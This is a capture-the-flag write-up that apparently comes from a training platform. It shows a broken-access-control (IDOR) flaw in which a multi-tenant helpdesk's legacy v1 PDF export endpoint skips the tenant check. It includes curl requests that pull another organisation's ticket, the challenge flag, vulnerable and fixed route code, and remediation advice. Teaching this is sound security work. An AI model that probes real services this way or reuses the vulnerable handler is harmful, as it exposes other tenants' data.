# Helper — Multi-Tenant Broken Access Control

**Platform:** WEBVERSE 2026  
**Category:** Web Exploitation  
**Vulnerability:** Broken Access Control / IDOR  
**Impact:** Cross-Tenant Data Exposure  
**Flag:** `WEBVERSE{30623c0b68606e82304683c262429c62}`

---

## 1. Challenge Overview

Helper is a multi-tenant helpdesk application used by several organizations.

The authenticated user operates as an agent for:

```text
Northwind Retail
```

Under normal conditions, the agent should only be able to access tickets belonging to Northwind Retail.

The challenge description suggested that there might be another way to access tickets beyond the normal web interface.

My objective was to investigate the ticket access mechanisms and determine whether tenant isolation was properly enforced.

## 2. Reconnaissance

After logging in, I inspected the ticket listing.

The application displayed the following Northwind tickets:

| Ticket ID | Subject |
|---|---|
| #4023 | New starter laptop request |
| #4022 | Refund not showing on statement |
| #4021 | POS terminal offline at store 12 |

Opening a ticket through the web interface used a UUID-based URL.

Example:

```text
/tickets/77b16688-0548-4c20-8da1-dc0ff0846840
```

The UUID made direct enumeration through the normal ticket interface less practical.

However, inspecting the ticket page revealed another access mechanism.

## 3. Discovering the PDF Export API

The ticket page also exposed an API endpoint:

```text
/api/v2/export/4023
```

Unlike the UUID-based interface, this endpoint used predictable sequential ticket numbers.

I decided to test whether the export endpoint enforced the same organization-level access restrictions.

Testing other ticket IDs through API v2 revealed that the endpoint did enforce tenant boundaries.

For example:

```text
/api/v2/export/1001
```

returned:

```http
403 Forbidden
```

The same behavior occurred for ticket 1002.

This indicated that API v2 had an organization-level authorization check.

However, the challenge hint suggested that there was more than one way to access a ticket.

## 4. Investigating the Legacy API

I considered whether an older API implementation might still be available.

Since the application exposed:

```text
/api/v2/export/
```

I tested the corresponding legacy endpoint:

```text
/api/v1/export/1001
```

Unexpectedly, the server returned a PDF successfully instead of rejecting the request.

This was a significant finding.

The legacy API appeared to allow access to tickets without applying the same tenant authorization checks as API v2.

## 5. Exploitation — Cross-Tenant Ticket Access

I downloaded ticket 1001 through the legacy API:

```bash
curl -o 1001.pdf \
"https://059b56df-8469-helper-f0b0d.mystery-challenges.webverselabs-pro.com/api/v1/export/1001"
```

Next, I extracted the PDF contents using `pdftotext`:

```bash
pdftotext 1001.pdf -
```

The extracted information revealed:

```text
#1001 - Vendor onboarding - API credentials

Organisation: brightline
Requester: it@brightline.test
Status: closed

Store the issued integration credentials against this ticket.

Attachment: integration-credentials.txt
```

The ticket belonged to a different organization:

```text
brightline
```

This confirmed that the legacy endpoint exposed cross-tenant information.

## 6. Extracting the Flag

The exported ticket contained an integration credential:

```text
Brightline payments integration key:
WEBVERSE{30623c0b68606e82304683c262429c62}
```

I also tested ticket 1002 through API v1.

That ticket belonged to another organization, Feldsons, but did not contain the challenge flag.

## 7. Final Flag

```text
WEBVERSE{30623c0b68606e82304683c262429c62}
```

## 8. Root Cause

The application had inconsistent authorization logic between API versions.

API v2 correctly verified that the authenticated agent belonged to the same organization as the requested ticket.

However, the legacy API v1 export endpoint omitted this tenant authorization check.

Conceptually, the vulnerable implementation behaved like:

```javascript
app.get('/api/v1/export/:id', async (req, res) => {
    const ticket = await getTicketById(req.params.id);

    if (!ticket) {
        return res.status(404).send('Not found');
    }

    return generatePDF(ticket, res);
});
```

The endpoint checked whether the ticket existed but did not verify whether the authenticated user was authorized to access its organization.

Because ticket IDs were sequential, an attacker could enumerate other organizations' tickets.

## 9. Recommended Fix

Enforce tenant-level authorization on every endpoint, including legacy API routes.

A secure implementation should verify the organization relationship before returning ticket data:

```javascript
app.get('/api/v1/export/:id', async (req, res) => {
    const ticket = await getTicketById(req.params.id);

    if (!ticket) {
        return res.status(404).send('Not found');
    }

    if (ticket.organization_id !== req.user.organization_id) {
        return res.status(403).send('Forbidden');
    }

    return generatePDF(ticket, res);
});
```

Additional security recommendations:

- Apply authorization checks consistently across API versions.
- Remove deprecated endpoints when they are no longer required.
- Enforce tenant isolation at the data-access layer.
- Avoid relying on unpredictable IDs as an authorization mechanism.
- Log and monitor unauthorized cross-tenant access attempts.
- Restrict access to exported PDFs and sensitive attachments.

## 10. Key Takeaway

This challenge demonstrated how a legacy API can undermine otherwise correctly implemented access controls.

Even when API v2 properly enforces tenant isolation, an older endpoint without equivalent authorization checks can expose sensitive information across organizations.

**Authentication identifies a user; authorization determines what that user is allowed to access. Every API endpoint must enforce both appropriately.**

---

**Flag:** `WEBVERSE{30623c0b68606e82304683c262429c62}`
